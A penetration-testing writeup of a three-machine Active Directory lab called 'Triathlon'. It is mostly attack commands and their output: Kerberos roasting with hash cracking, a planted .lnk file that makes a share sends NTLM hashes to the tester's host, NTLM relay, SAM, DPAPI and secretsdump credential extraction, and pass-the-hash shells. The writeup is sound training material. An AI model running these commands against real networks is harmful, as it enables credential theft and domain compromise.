---
title: "HackSmarter: Triathlon"
description: Full writeup for Triathlon on HackSmarter
date: 2026-12-12
tags:
  - hacksmarter
  - AD
image: /assets/img/posts/triathlon/cover.png
difficulty: Hard
categories:
  - Writeups
  - HackSmarter
  - AD Exploitation
author: tr3m0x
permalink: /blog/writeups/hsm/triathlon/
published: true
---


## Scenario

Triathlon is a three-machine Active Directory lab on HackSmarter themed around the 2025 U.S. Elite Triathlon National Team. Starting from a fully black-box position with no credentials, the engagement requires OSINT, blind Kerberoasting, NTLM relay, DPAPI extraction, and ADCS exploitation to achieve full domain compromise.

## Objective and Scope

The 2025 U.S. Elite Triathlon National Team has requested a penetration test on its internal network. They have granted access to their network via VPN, but no other information has been provided. Successful testers should prove full compromise by providing the NTLM hash for the "krbtgt" account.

Treat this like a real engagement, keeping in mind that only the lab environment assets are in scope for active testing.

![scope](/assets/img/posts/triathlon/scope.png)


## Reconnaissance

### BIKE-SRV — Web Server (10.1.41.183)

```zsh
Nmap 7.991 scan initiated Fri Dec 11 21:25:16 2026 as: /usr/lib/nmap/nmap -vvv -p 80,135,139,445,3389 -4 -Pn -oN Bike.scan 10.1.41.183
Nmap scan report for 10.1.41.183
Host is up, received user-set (0.18s latency).
Scanned at 2026-12-11 21:25:17 UTC for 0s

PORT     STATE SERVICE       REASON
80/tcp   open  http          syn-ack ttl 126
135/tcp  open  msrpc         syn-ack ttl 126
139/tcp  open  netbios-ssn   syn-ack ttl 126
445/tcp  open  microsoft-ds  syn-ack ttl 126
3389/tcp open  ms-wbt-server syn-ack ttl 126

Read data files from: /usr/share/nmap
# Nmap done at Fri Dec 11 21:25:17 2026 -- 1 IP address (1 host up) scanned in 0.76 seconds
```

### RUN-SRV — Domain Controller (10.1.7.165)

```zsh
# Nmap 7.991 scan initiated Fri Dec 11 21:25:39 2026 as: /usr/lib/nmap/nmap -vvv -p 53,88,139,135,389,445,464,593,636,3268,3269,3389,5985,9389,49664,49667,49668,62639,62641,62653,62667,62682 -4 -Pn -oN Run.scan 10.1.7.165
Nmap scan report for RUN-SRV.tri.lab (10.1.7.165)
Host is up, received user-set (0.22s latency).
Scanned at 2026-12-11 21:25:39 UTC for 0s

PORT      STATE SERVICE          REASON
53/tcp    open  domain           syn-ack ttl 126
88/tcp    open  kerberos-sec     syn-ack ttl 126
135/tcp   open  msrpc            syn-ack ttl 126
139/tcp   open  netbios-ssn      syn-ack ttl 126
389/tcp   open  ldap             syn-ack ttl 126
445/tcp   open  microsoft-ds     syn-ack ttl 126
464/tcp   open  kpasswd5         syn-ack ttl 126
593/tcp   open  http-rpc-epmap   syn-ack ttl 126
636/tcp   open  ldapssl          syn-ack ttl 126
3268/tcp  open  globalcatLDAP    syn-ack ttl 126
3269/tcp  open  globalcatLDAPssl syn-ack ttl 126
3389/tcp  open  ms-wbt-server    syn-ack ttl 126
5985/tcp  open  wsman            syn-ack ttl 126
9389/tcp  open  adws             syn-ack ttl 126

Read data files from: /usr/share/nmap
# Nmap done at Fri Dec 11 21:25:39 2026 -- 1 IP address (1 host up) scanned in 0.67 seconds
```

### SWIM-SRV — Certificate Authority (10.1.250.215)

```zsh
# Nmap 7.991 scan initiated Fri Dec 11 21:25:50 2026 as: /usr/lib/nmap/nmap -vvv -p 135,445,3389,49667,49682 -4 -Pn -oN Swim.scan 10.1.250.215
Nmap scan report for 10.1.250.215
Host is up, received user-set (0.13s latency).
Scanned at 2026-12-11 21:25:51 UTC for 0s

PORT      STATE SERVICE       REASON
135/tcp   open  msrpc         syn-ack ttl 126
445/tcp   open  microsoft-ds  syn-ack ttl 126
3389/tcp  open  ms-wbt-server syn-ack ttl 126
49667/tcp open  unknown       syn-ack ttl 126
49682/tcp open  unknown       syn-ack ttl 126

Read data files from: /usr/share/nmap
# Nmap done at Fri Dec 11 21:25:51 2026 -- 1 IP address (1 host up) scanned in 0.69 seconds
```

### SMB Fingerprinting

Quick SMB fingerprinting revealed the domain `tri.lab`, identified RUN-SRV as the DC, and showed that **SMB signing is disabled** on both BIKE-SRV and SWIM-SRV. Guest access was disabled on all three hosts, but null authentication worked on the DC (though shares couldn't be enumerated).

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc smb hosts.txt -u guest -p ''
SMB         10.1.7.165      445    RUN-SRV          [*] Windows Server 2022 Build 20348 x64 (name:RUN-SRV) (domain:tri.lab) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.250.215    445    SWIM-SRV         [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.41.183     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.7.165      445    RUN-SRV          [-] tri.lab\guest: STATUS_ACCOUNT_DISABLED
SMB         10.1.250.215    445    SWIM-SRV         [-] tri.lab\guest: STATUS_ACCOUNT_DISABLED
SMB         10.1.41.183     445    BIKE-SRV         [-] tri.lab\guest: STATUS_ACCOUNT_DISABLED

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc smb hosts.txt -u '' -p ''
SMB         10.1.7.165      445    RUN-SRV          [*] Windows Server 2022 Build 20348 x64 (name:RUN-SRV) (domain:tri.lab) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.41.183     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.250.215    445    SWIM-SRV         [*] Windows Server 2022 Build 20348 x64 (name:SWIM-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.7.165      445    RUN-SRV          [+] tri.lab\:
SMB         10.1.41.183     445    BIKE-SRV         [-] tri.lab\: STATUS_ACCESS_DENIED
SMB         10.1.250.215    445    SWIM-SRV         [-] tri.lab\: STATUS_ACCESS_DENIED

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc smb 10.1.7.165 -u '' -p '' --shares
SMB         10.1.7.165      445    RUN-SRV          [*] Windows Server 2022 Build 20348 x64 (name:RUN-SRV) (domain:tri.lab) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.1.7.165      445    RUN-SRV          [+] tri.lab\:
SMB         10.1.7.165      445    RUN-SRV          [-] Error enumerating shares: STATUS_ACCESS_DENIED
```

### Web Enumeration — Dead End

BIKE-SRV was running IIS on port 80. It showed a weird JavaScript popup with "Goose_luvs_crocs" and then the default IIS welcome page.

![web_pop](/assets/img/posts/triathlon/web_pop.png)

![web_iis](/assets/img/posts/triathlon/web_iis_dfault.png)

Directory brute-forcing with both dirsearch and ffuf turned up nothing.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ dirsearch -u http://10.1.41.183/

  _|. _ _  _  _  _ _|_    v0.5.0
 (_||| _) (/_(_|| (_| )

Extensions: php, asp, aspx, jsp, html, htm | HTTP method: GET | Threads: 25 | Wordlist size: 12296

Target: http://10.1.41.183/

[13:24:12] Scanning:
[13:24:38] 403 -   312B - /\..\..\..\..\..\..\..\..\..\etc\passwd
[13:26:06] 400 -   324B - /Office/graph.php#xxe

Task Completed
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ ffuf -u http://10.1.41.183/FUZZ -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -e .aspx,.html,.txt,.sql,.bak -ac

       v2.3.0
________________________________________________

 :: Method           : GET
 :: URL              : http://10.1.41.183/FUZZ
 :: Wordlist         : FUZZ: /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt
 :: Extensions       : .aspx .html .txt .sql .bak
 :: Timeout          : 10
 :: Threads          : 40
________________________________________________

.                       [Status: 200, Size: 748, Words: 28, Lines: 33, Duration: 280ms]
:: Progress: [258042/258042] :: Job [1/1] :: 177 req/sec :: Duration: [0:22:36] :: Errors: 0 ::
```



## Initial Access — OSINT + Blind Kerberoasting

### OSINT — Real Athlete Names

At this point I had no credentials and all standard enumeration was exhausted. I also tried Kerbrute with generic username lists from SecLists — no hits after a long run. So I went back to the lab description: it specifically mentioned the **"2025 U.S. Elite Triathlon National Team"**. This level of detail felt intentional, so I searched for the actual team roster.

![google](/assets/img/posts/triathlon/google_search_names.png)

Google's AI overview gave me the full list of names.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ cat names.txt
Gwen Jorgensen
Kirsten Kasper
Taylor Knibb
Summer Rappaport
Gina Sereno
Taylor Spivey
Morgan Pearson
John Reed
Seth Rider
```

I generated username variations with username-anarchy and re-ran Kerbrute.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ /opt/username-anarchy-extended/username-anarchy --input-file names.txt > usernames.txt
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ wc -l usernames.txt
199 usernames.txt
```

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ kerbrute userenum -d tri.lab --dc 10.1.7.165 usernames.txt

    __             __               __
   / /_____  _____/ /_  _______  __/ /____
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/

Version: v1.0.3 (9dad6e1) - 12/12/26 - Ronnie Flathers @ropnop

2026/12/12 13:51:43 >  Using KDC(s):
2026/12/12 13:51:43 >  	10.1.7.165:88

2026/12/12 13:51:45 >  [+] VALID USERNAME:	 t.spivey@tri.lab
2026/12/12 13:51:46 >  [+] VALID USERNAME:	 m.pearson@tri.lab
2026/12/12 13:51:46 >  [+] VALID USERNAME:	 j.reed@tri.lab
2026/12/12 13:51:47 >  Done! Tested 199 usernames (3 valid) in 3.867 seconds
```

Three valid domain users.

### AS-REP Roasting

I checked for accounts with Kerberos pre-authentication disabled.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ impacket-GetNPUsers tri.lab/ -usersfile valid_users.txt -request -no-pass
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

$krb5asrep$23$t.spivey@TRI.LAB:070a165ca9d1d4ab...
[-] User m.pearson doesn't have UF_DONT_REQUIRE_PREAUTH set
[-] User j.reed doesn't have UF_DONT_REQUIRE_PREAUTH set
```

`t.spivey` had no pre-authentication required. However, the AS-REP hash was **not crackable** — not with rockyou, not with massive wordlists from weakpass, not even with a custom wordlist built from OSINT on Taylor Spivey.

### Blind Kerberoasting via No-Preauth

With `t.spivey`'s AS-REP roasting account, I could perform **blind Kerberoasting** using Impacket's `-no-preauth` option. This technique uses a no-preauth account to request TGS tickets for other users without needing any valid credentials.

![no-preauth](/assets/img/posts/triathlon/impacket_no-preauth_option.png)

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ impacket-GetUserSPNs tri.lab/ -no-preauth t.spivey -usersfile valid_users.txt -request
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[-] Principal: t.spivey - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
[-] Principal: m.pearson - Kerberos SessionError: KDC_ERR_S_PRINCIPAL_UNKNOWN(Server not found in Kerberos database)
$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$175d0c7ae585813c52c3f21c95e7a678$6bafe9ba66a9e90...
```

`j.reed` had an SPN registered. The TGS hash was initially not crackable with straight rockyou, but adding hashcat's `best66` rule did the trick.

```zsh
hashcat '<hash>' Security/rockyou.txt -r /usr/share/hashcat/rules/best66.rule

$krb5tgs$23$*j.reed$TRI.LAB$j.reed*$175d0c7ae585...[REDACTED]

Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 13100 (Kerberos 5, etype 23, TGS-REP)
Speed.#01........:   107.1 MH/s (6.35ms) @ Accel:35 Loops:64 Thr:32 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)

Started: Sat Dec 12 15:53:57 2026
Stopped: Sat Dec 12 15:54:00 2026
```


## AD Enumeration as j.reed

### Domain Users

With `j.reed`'s credentials, I enumerated all domain users via LDAP. This revealed additional accounts: `e.ackerlund`, `m.pearson`, and notably `j.reed_adm` — an admin account for j.reed.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc ldap 10.1.7.165 -u j.reed -p '[REDACTED]' --users-export domain_users.txt
LDAP        10.1.7.165      389    RUN-SRV          [*] Windows Server 2022 Build 20348 (name:RUN-SRV) (domain:tri.lab) (signing:None) (channel binding:Never)
LDAP        10.1.7.165      389    RUN-SRV          [+] tri.lab\j.reed:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [*] Enumerated 8 domain users: tri.lab
LDAP        10.1.7.165      389    RUN-SRV          -Username-                    -Last PW Set-       -BadPW-  -Description-
LDAP        10.1.7.165      389    RUN-SRV          Administrator                 2025-10-03 21:35:16 0        Built-in account for administering the computer/domain
LDAP        10.1.7.165      389    RUN-SRV          Guest                         <never>             0        Built-in account for guest access to the computer/domain
LDAP        10.1.7.165      389    RUN-SRV          krbtgt                        2025-10-03 21:54:59 0        Key Distribution Center Service Account
LDAP        10.1.7.165      389    RUN-SRV          t.spivey                      2025-10-03 21:59:21 4
LDAP        10.1.7.165      389    RUN-SRV          j.reed                        2025-10-03 22:00:09 0
LDAP        10.1.7.165      389    RUN-SRV          e.ackerlund                   2025-10-03 22:01:04 0
LDAP        10.1.7.165      389    RUN-SRV          m.pearson                     2025-10-04 00:59:53 4
LDAP        10.1.7.165      389    RUN-SRV          j.reed_adm                    2025-10-06 17:03:55 0
LDAP        10.1.7.165      389    RUN-SRV          [*] Writing 8 local users to domain_users.txt
```

Password spraying the cracked password against all users yielded no additional hits.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc ldap 10.1.7.165 -u domain_users.txt -p '[REDACTED]' --continue-on-success
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\Administrator:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\Guest:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\krbtgt:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\t.spivey:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [+] tri.lab\j.reed:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\e.ackerlund:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\m.pearson:[REDACTED]
LDAP        10.1.7.165      389    RUN-SRV          [-] tri.lab\j.reed_adm:[REDACTED]
```

### Access Check

Neither RDP nor WinRM gave us a shell — no `(Pwn3d!)` on any host.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc rdp hosts.txt -u j.reed -p '[REDACTED]'
RDP         10.1.250.215    3389   SWIM-SRV         [*] Windows Server 2022 Build 20348 (name:SWIM-SRV) (domain:tri.lab) (nla:True)
RDP         10.1.41.183     3389   BIKE-SRV         [*] Windows Server 2022 Build 20348 (name:BIKE-SRV) (domain:tri.lab) (nla:True)
RDP         10.1.7.165      3389   RUN-SRV          [*] Windows Server 2022 Build 20348 (name:RUN-SRV) (domain:tri.lab) (nla:True)
RDP         10.1.250.215    3389   SWIM-SRV         [+] tri.lab\j.reed:[REDACTED]
RDP         10.1.41.183     3389   BIKE-SRV         [+] tri.lab\j.reed:[REDACTED]
RDP         10.1.7.165      3389   RUN-SRV          [+] tri.lab\j.reed:[REDACTED]
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00

┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc winrm hosts.txt -u j.reed -p '[REDACTED]'
WINRM       10.1.7.165      5985   RUN-SRV          [*] Windows Server 2022 Build 20348 (name:RUN-SRV) (domain:tri.lab)
WINRM       10.1.250.215    5985   SWIM-SRV         [*] Windows Server 2022 Build 20348 (name:SWIM-SRV) (domain:tri.lab)
WINRM       10.1.41.183     5985   BIKE-SRV         [*] Windows Server 2022 Build 20348 (name:BIKE-SRV) (domain:tri.lab)
WINRM       10.1.7.165      5985   RUN-SRV          [-] tri.lab\j.reed:[REDACTED]
WINRM       10.1.250.215    5985   SWIM-SRV         [-] tri.lab\j.reed:[REDACTED]
WINRM       10.1.41.183     5985   BIKE-SRV         [-] tri.lab\j.reed:[REDACTED]
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

### BloodHound Collection

I collected BloodHound data early using [rustyAD](https://github.com/tr3m0x/rustyAD) (a Rust reimplementation of bloodyAD I built).

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ rustyad -d tri.lab -u 'j.reed' -p '[REDACTED]' -H 10.1.7.165 -i 10.1.7.165 get bloodhound
2026-12-12T15:14:38.364198Z  INFO Connected to 10.1.7.165 (domain: tri.lab)
2026-12-12T15:14:38.711550Z  INFO BloodHound collection: domain=tri.lab, sid=S-1-5-21-542797205-3952052766-1175187200
2026-12-12T15:14:38.711570Z  INFO Collecting all AD objects...
2026-12-12T15:14:38.711573Z  INFO Collecting from: DC=tri,DC=lab
2026-12-12T15:14:40.329411Z  INFO   253 entries from DC=tri,DC=lab
2026-12-12T15:14:40.329438Z  INFO Collecting from: CN=Configuration,DC=tri,DC=lab
2026-12-12T15:14:43.797752Z  INFO   1644 entries from CN=Configuration,DC=tri,DC=lab
2026-12-12T15:14:43.797842Z  INFO Collecting from: DC=DomainDnsZones,DC=tri,DC=lab
2026-12-12T15:14:44.192402Z  INFO   42 entries from DC=DomainDnsZones,DC=tri,DC=lab
2026-12-12T15:14:44.192523Z  INFO Collecting from: DC=ForestDnsZones,DC=tri,DC=lab
2026-12-12T15:14:44.573080Z  INFO   18 entries from DC=ForestDnsZones,DC=tri,DC=lab
2026-12-12T15:14:44.573166Z  INFO Collected 1957 raw entries total
2026-12-12T15:14:44.587008Z  INFO BH output: 9 users, 3 computers, 53 groups, 1 OUs, 2 GPOs, 1 domains, 76 containers, 1 sites, 1 siteservers
2026-12-12T15:14:44.587017Z  INFO ADCS: 33 certtemplates, 1 enterprisecas, 1 rootcas, 1 aiacas, 1 ntauthstores, 3 issuancepolicies
2026-12-12T15:14:44.609963Z  INFO BloodHound ZIP written to 20261212151444_rustyad.zip
BloodHound ZIP written to 20261212151444_rustyad.zip
```

BloodHound showed that `j.reed` had no useful outbound permissions — just standard Domain Users membership with cert enrollment rights.

![j.reed](/assets/img/posts/triathlon/j.reed.png)

### SMB Shares

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc smb hosts.txt -u j.reed -p '[REDACTED]' --shares
SMB         10.1.7.165      445    RUN-SRV          [+] tri.lab\j.reed:[REDACTED]
SMB         10.1.41.183     445    BIKE-SRV         [+] tri.lab\j.reed:[REDACTED]
SMB         10.1.250.215    445    SWIM-SRV         [+] tri.lab\j.reed:[REDACTED]
SMB         10.1.41.183     445    BIKE-SRV         [*] Enumerated shares
SMB         10.1.41.183     445    BIKE-SRV         Share           Permissions            Remark
SMB         10.1.41.183     445    BIKE-SRV         -----           -----------            ------
SMB         10.1.41.183     445    BIKE-SRV         ADMIN$                                 Remote Admin
SMB         10.1.41.183     445    BIKE-SRV         C$                                     Default share
SMB         10.1.41.183     445    BIKE-SRV         IPC$            READ                   Remote IPC
SMB         10.1.7.165      445    RUN-SRV          [*] Enumerated shares
SMB         10.1.7.165      445    RUN-SRV          Share           Permissions            Remark
SMB         10.1.7.165      445    RUN-SRV          -----           -----------            ------
SMB         10.1.7.165      445    RUN-SRV          ADMIN$                                 Remote Admin
SMB         10.1.7.165      445    RUN-SRV          C$                                     Default share
SMB         10.1.7.165      445    RUN-SRV          IPC$            READ                   Remote IPC
SMB         10.1.7.165      445    RUN-SRV          NETLOGON        READ                   Logon server share
SMB         10.1.7.165      445    RUN-SRV          SYSVOL          READ                   Logon server share
SMB         10.1.250.215    445    SWIM-SRV         [*] Enumerated shares
SMB         10.1.250.215    445    SWIM-SRV         Share           Permissions            Remark
SMB         10.1.250.215    445    SWIM-SRV         -----           -----------            ------
SMB         10.1.250.215    445    SWIM-SRV         ADMIN$                                 Remote Admin
SMB         10.1.250.215    445    SWIM-SRV         C$                                     Default share
SMB         10.1.250.215    445    SWIM-SRV         IPC$            READ                   Remote IPC
SMB         10.1.250.215    445    SWIM-SRV         TransitionZone$ READ,WRITE
Running nxc against 3 targets ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━ 100% 0:00:00
```

SWIM-SRV had a `TransitionZone$` share with READ/WRITE access — but it was empty.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ impacket-smbclient 'j.reed':'[REDACTED]'@10.1.250.215
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

Type help for list of commands
# use TransitionZone$
# ls
drw-rw-rw-          0  Mon Oct  5 15:26:48 2026 .
drw-rw-rw-          0  Fri Oct  3 22:18:21 2025 ..
```


## NTLM Relay — Admin on BIKE-SRV

### NTLM Theft via Writable Share

Since the `TransitionZone$` share was writable and empty, I planted a malicious `.lnk` file to steal NTLM credentials from anyone browsing it.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ /opt/ntlm_theft/ntlm_theft.py -g lnk -s 10.200.139.224 -f 'openme'
Created: openme/openme.lnk (BROWSE TO FOLDER)
Generation Complete.
```

```zsh
# put openme/openme.lnk
```

Responder caught `e.ackerlund`'s NTLMv2 hash almost immediately, but it was not crackable.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ sudo responder -I tun0 -wv
...
[SMB] NTLMv2-SSP Client   : 10.1.250.215
[SMB] NTLMv2-SSP Username : TRI\e.ackerlund
[SMB] NTLMv2-SSP Hash     : e.ackerlund::TRI:0469f7970d862036:[REDACTED]
```

### NTLM Relay to BIKE-SRV

Since both BIKE-SRV and SWIM-SRV had **SMB signing disabled**, and the NTLM authentication was coming from SWIM-SRV, I could relay it to BIKE-SRV. I set up ntlmrelayx in SOCKS mode.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ ntlmrelayx.py -socks -smb2support -tf smb_targets.txt
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Protocol Client SMB loaded..
[*] SOCKS proxy started. Listening on 127.0.0.1:1080
[*] SMB Socks Plugin loaded..
[*] Setting up SMB Server on port 445
...
[*] Servers started, waiting for connections
```

Configured proxychains to use the SOCKS proxy.

```text
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ tail -n 1 /etc/proxychains4.conf
socks5 127.0.0.1 1080
```

The relay caught the authentication and established the SOCKS session.

```zsh
...
[*] (SMB): Received connection from TRI/e.ackerlund at SWIM-SRV, connection will be relayed after re-authentication
```

Testing through the relay showed `e.ackerlund` has **admin access** on BIKE-SRV.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ proxychains4 -q nxc smb 10.1.41.183 -u 'E.ACKERLUND' -p 'anything' -d TRI
SMB         10.1.41.183     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 (name:BIKE-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.41.183     445    BIKE-SRV         [+] TRI\E.ACKERLUND:anything (Guest)(Pwn3d!)
```

### SAM Dump on BIKE-SRV

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ proxychains4 -q nxc smb 10.1.41.183 -u 'E.ACKERLUND' -p 'anything' -d TRI --sam
SMB         10.1.41.183     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 (name:BIKE-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.41.183     445    BIKE-SRV         [+] TRI\E.ACKERLUND:anything (Guest)(Pwn3d!)
SMB         10.1.41.183     445    BIKE-SRV         [*] Dumping SAM hashes
SMB         10.1.41.183     445    BIKE-SRV         Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
SMB         10.1.41.183     445    BIKE-SRV         Guest:501:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
SMB         10.1.41.183     445    BIKE-SRV         DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
SMB         10.1.41.183     445    BIKE-SRV         WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
SMB         10.1.41.183     445    BIKE-SRV         [+] Added 4 SAM hashes to the database
```

### Shell on BIKE-SRV

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ evil-winrm-py -i 10.1.41.183 -u Administrator -H [REDACTED]
          _ _            _
  _____ _(_| |_____ __ _(_)_ _  _ _ _ __ ___ _ __ _  _
 / -_\ V | | |___\ V  V | | ' \| '_| '  |___| '_ | || |
 \___|\_/|_|_|    \_/\_/|_|_||_|_| |_|_|_|  | .__/\_, |
                                            |_|   |__/  v1.7.0

[*] Connecting to '10.1.41.183:5985' as 'Administrator'
evil-winrm-py PS C:\Users\Administrator\Documents>
```


## Lateral Movement — DPAPI to SWIM-SRV

### DPAPI Credential Extraction

Nothing special on BIKE-SRV itself, but I noticed a folder for `m.pearson`. I used nxc to extract DPAPI-protected credentials and found a scheduled task with `m.pearson`'s password.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc smb 10.1.41.183 -u Administrator -H [REDACTED] --dpapi
SMB         10.1.41.183     445    BIKE-SRV         [*] Windows Server 2022 Build 20348 x64 (name:BIKE-SRV) (domain:tri.lab) (signing:False) (SMBv1:False)
SMB         10.1.41.183     445    BIKE-SRV         [+] tri.lab\Administrator:[REDACTED] (Pwn3d!)
SMB         10.1.41.183     445    BIKE-SRV         [*] Dumping LSA secrets to get DPAPI SYSTEM keys
SMB         10.1.41.183     445    BIKE-SRV         dpapi_machinekey:[REDACTED]
SMB         10.1.41.183     445    BIKE-SRV         dpapi_userkey:[REDACTED]
SMB         10.1.41.183     445    BIKE-SRV         [*] Collecting DPAPI Users masterkeys
SMB         10.1.41.183     445    BIKE-SRV         [*] Collecting DPAPI SYSTEM masterkeys
SMB         10.1.41.183     445    BIKE-SRV         [+] Got 64 decrypted masterkeys.
SMB         10.1.41.183     445    BIKE-SRV         [+] Looting secrets...
SMB         10.1.41.183     445    BIKE-SRV         [SYSTEM][CREDENTIAL] Domain:batch=TaskScheduler:Task:{05ED75C9-D142-4009-87EA-9FD720049C08} - TRI\m.pearson:[REDACTED]
SMB         10.1.41.183     445    BIKE-SRV         [+] Dumped 1 DPAPI secrets to /home/tr3m0x/.nxc/logs/dpapi/BIKE-SRV_10.1.41.183_2026-12-12_154222
```

BloodHound showed `m.pearson` had no special outbound permissions either — just standard Domain Users.

![m.pearson](/assets/img/posts/triathlon/m.pearson.png)

### Admin on SWIM-SRV

Testing `m.pearson`'s credentials revealed WinRM access and **Pwn3d** on SWIM-SRV.

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ nxc winrm hosts.txt -u m.pearson -p '[REDACTED]'
WINRM       10.1.41.183     5985   BIKE-SRV         [*] Windows Server 2022 Build 20348 (name:BIKE-SRV) (domain:tri.lab)
WINRM       10.1.7.165      5985   RUN-SRV          [*] Windows Server 2022 Build 20348 (name:RUN-SRV) (domain:tri.lab)
WINRM       10.1.250.215    5985   SWIM-SRV         [*] Windows Server 2022 Build 20348 (name:SWIM-SRV) (domain:tri.lab)
WINRM       10.1.41.183     5985   BIKE-SRV         [-] tri.lab\m.pearson:[REDACTED]
WINRM       10.1.7.165      5985   RUN-SRV          [-] tri.lab\m.pearson:[REDACTED]
WINRM       10.1.250.215    5985   SWIM-SRV         [+] tri.lab\m.pearson:[REDACTED] (Pwn3d!)
```

### Secrets Dump on SWIM-SRV

```zsh
┌──(tr3m0x㉿kali)-[~/Security/HackSmarter/Triathlon]
└─$ impacket-secretsdump m.pearson:'[REDACTED]'@10.1.250.215
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies

[*] Service RemoteRegistry is in stopped state
[*] Starting service RemoteRegistry
[*] Target system bootKey: 0x4b8351c15f1f2262204c33ea91713bd1
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
DefaultAccount:503:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
WDAGUtilityAccount:504:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
[*] Dumping cached domain logon information (domain/username:hash)
TRI.LAB/Administrator:[REDACTED]
TRI.LAB/e.ackerlund:[REDACTED]
TRI.LAB/j.reed_adm:[REDACTED]
[*] Dumping LSA Secrets
[*] $MACHINE.ACC
TRI\SWIM-SRV$:aes256-cts-hmac-sha1-96:[REDACTED]
TRI\SWIM-SRV$:aes128-cts-hmac-sha1-96:[REDACTED]
TRI\SWIM-SRV$:des-cbc-md5:[REDACTED]
TRI\SWIM-SRV$:plain_password_hex:[REDACTED]
TRI\SWIM-SRV$:aad3b435b51404eeaad3b435b51404ee:[REDACTED]:::
